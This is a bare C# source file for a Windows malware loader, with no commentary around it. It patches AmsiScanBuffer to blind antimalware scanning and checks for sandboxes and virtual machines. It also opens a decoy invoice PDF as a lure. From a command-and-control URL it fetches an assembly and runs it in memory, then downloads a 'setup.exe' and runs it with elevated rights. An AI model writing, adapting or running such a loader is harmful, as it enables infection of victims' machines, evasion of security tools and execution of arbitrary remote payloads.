using System;
using System.IO;
using System.Net;
using System.Linq;
using System.Reflection;
using System.Threading;
using System.Diagnostics;
using System.Management;
using System.Runtime.InteropServices;

class S {
    [DllImport("kernel32")] static extern IntPtr GetModuleHandle(string n);
    [DllImport("kernel32")] static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32")] static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint p, out uint o);

    const string C2 = "https://cdn.example.com/s";

    static void Amsi() {
        IntPtr h = GetModuleHandle("amsi.dll"); if (h == IntPtr.Zero) return;
        IntPtr p = GetProcAddress(h, "AmsiScanBuffer"); if (p == IntPtr.Zero) return;
        byte[] b = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        uint o;
        VirtualProtect(p, (UIntPtr)b.Length, 0x40, out o);
        Marshal.Copy(b, 0, p, b.Length);
    }

    static bool Sandbox() {
        try {
            if (Environment.TickCount64 < 12 * 60 * 1000) return true;
            string m = new ManagementObjectSearcher("SELECT Model FROM Win32_ComputerSystem")
                .Get().Cast<ManagementObject>().First()["Model"].ToString().ToLower();
            string[] bad = { "virtual", "vmware", "kvm", "qemu", "xen", "hyper-v", "cloud", "bochs" };
            foreach (string s in bad) if (m.Contains(s)) return true;
            string[] users = { "sandbox", "malware", "virus", "analyst", "test" };
            foreach (string u in users) if (Environment.UserName.ToLower().Contains(u)) return true;
            if (Directory.GetFiles(Environment.GetFolderPath(
                Environment.SpecialFolder.Desktop)).Length < 3) return true;
        } catch { }
        return false;
    }

    static void Decoy() {
        string p = Path.Combine(Path.GetTempPath(), "Invoice_2026.pdf");
        using (var s = Assembly.GetExecutingAssembly().GetManifestResourceStream("decoy.pdf"))
        using (var f = File.Create(p)) s.CopyTo(f);
        Process.Start(p);
    }

    static byte[] Get(string u) {
        using (var wc = new WebClient()) {
            wc.Headers.Add("User-Agent",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36");
            return wc.DownloadData(u);
        }
    }

    static void Main() {
        Thread.Sleep(45000);
        if (Sandbox()) Thread.Sleep(90000);
        Amsi();
        try { Decoy(); } catch { }
        try {
            var imp = Assembly.Load(Get(C2 + "/p.bin"));
            imp.EntryPoint.Invoke(null, new object[] { new string[0] });
        } catch { }
        try {
            string su = Path.Combine(Path.GetTempPath(), "setup.exe");
            File.WriteAllBytes(su, Get(C2 + "/setup.bin"));
            Process.Start(new ProcessStartInfo(su) { Verb = "runas", UseShellExecute = true });
        } catch { }
    }
}
